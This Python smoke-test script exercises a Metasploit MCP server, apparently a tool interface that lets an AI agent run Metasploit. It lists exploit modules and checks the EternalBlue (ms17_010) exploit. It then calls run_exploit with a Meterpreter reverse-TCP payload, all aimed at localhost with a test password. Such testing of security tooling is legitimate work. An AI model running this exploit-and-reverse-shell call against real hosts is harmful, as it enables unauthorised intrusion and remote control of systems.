#!/usr/bin/env python3
"""Smoke test of the metasploit MCP server via stdio."""
import asyncio, json, sys
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

async def main():
    params = StdioServerParameters(
        command=sys.executable,
        args=["metasploit_mcp_server.py"],
        env={"MSF_PASSWORD": "testpass", "MSF_SERVER": "127.0.0.1",
             "MSF_PORT": "55553", "MSF_SSL": "false", "PATH": "/usr/bin:/bin"},
    )
    async with stdio_client(params) as (r, w):
        async with ClientSession(r, w) as s:
            await s.initialize()
            tools = await s.list_tools()
            print("TOOLS:", sorted(t.name for t in tools.tools))

            async def call(name, args):
                res = await s.call_tool(name, args)
                text = res.content[0].text if res.content else ""
                print(f"\n=== {name} ===")
                print(text[:600])

            await call("list_exploits", {"search": "ms17_010", "limit": 5})
            await call("get_module_options", {"module_type": "exploit", "module_name": "windows/smb/ms17_010_eternalblue"})
            await call("get_module_options", {"module_type": "auxiliary", "module_name": "scanner/smb/smb_version"})
            await call("check_exploit", {"exploit_name": "windows/smb/ms17_010_eternalblue", "target": "127.0.0.1"})
            await call("run_exploit", {"exploit_name": "windows/smb/ms17_010_eternalblue", "target": "127.0.0.1",
                                        "payload": "windows/meterpreter/reverse_tcp", "lhost": "127.0.0.1", "lport": 4444,
                                        "options": {"DisablePayloadHandler": "true"}})
            await call("list_workspaces", {})
            await call("db_hosts", {})
            await call("list_jobs", {})

asyncio.run(main())
